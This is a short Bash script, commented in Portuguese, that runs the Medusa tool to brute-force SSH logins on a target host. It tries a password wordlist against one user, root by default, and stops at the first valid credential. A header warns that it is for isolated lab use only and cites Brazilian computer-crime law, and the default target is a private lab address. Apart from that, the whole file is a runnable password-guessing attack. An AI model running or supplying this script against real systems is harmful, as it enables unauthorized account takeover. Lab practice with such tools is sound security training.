#!/usr/bin/env bash
#
# ssh_bruteforce.sh
# -----------------------------------------------------------------------------
# Simulação de ataque de força bruta contra o serviço SSH usando Medusa.
#
# ⚠️  USO EXCLUSIVAMENTE EDUCACIONAL / LABORATÓRIO ISOLADO.
#     Nunca execute contra sistemas de terceiros sem autorização explícita.
#     Lei nº 12.737/2012 (Lei Carolina Dieckmann) e Marco Civil da Internet.
# -----------------------------------------------------------------------------
set -euo pipefail

# --- Parâmetros (ajuste conforme seu laboratório) ---------------------------
TARGET_IP="${1:-192.168.56.101}"            # IP da máquina-alvo (VM de lab)
USER="${2:-root}"                            # Usuário a testar
WORDLIST="${3:-wordlist/passwords.txt}"      # Caminho da wordlist
PORT="${4:-22}"                              # Porta do serviço SSH

# --- Verificações básicas ---------------------------------------------------
if ! command -v medusa >/dev/null 2>&1; then
    echo "[!] Medusa não encontrado. Instale com: sudo apt install medusa -y"
    exit 1
fi

if [[ ! -f "${WORDLIST}" ]]; then
    echo "[!] Wordlist não encontrada: ${WORDLIST}"
    exit 1
fi

# --- Execução ----------------------------------------------------------------
echo "[*] Alvo .......: ${TARGET_IP}:${PORT}"
echo "[*] Usuário ....: ${USER}"
echo "[*] Wordlist ...: ${WORDLIST}"
echo "[*] Protocolo ..: SSH"
echo "[*] Iniciando ataque de força bruta (ambiente de laboratório)..."
echo

# -h  host alvo      -u  usuário      -P  arquivo de senhas
# -M  módulo (ssh)   -n  porta        -t  threads paralelas
# -f  para no primeiro par válido encontrado
medusa \
    -h "${TARGET_IP}" \
    -u "${USER}" \
    -P "${WORDLIST}" \
    -M ssh \
    -n "${PORT}" \
    -t 4 \
    -f

echo
echo "[*] Execução finalizada."
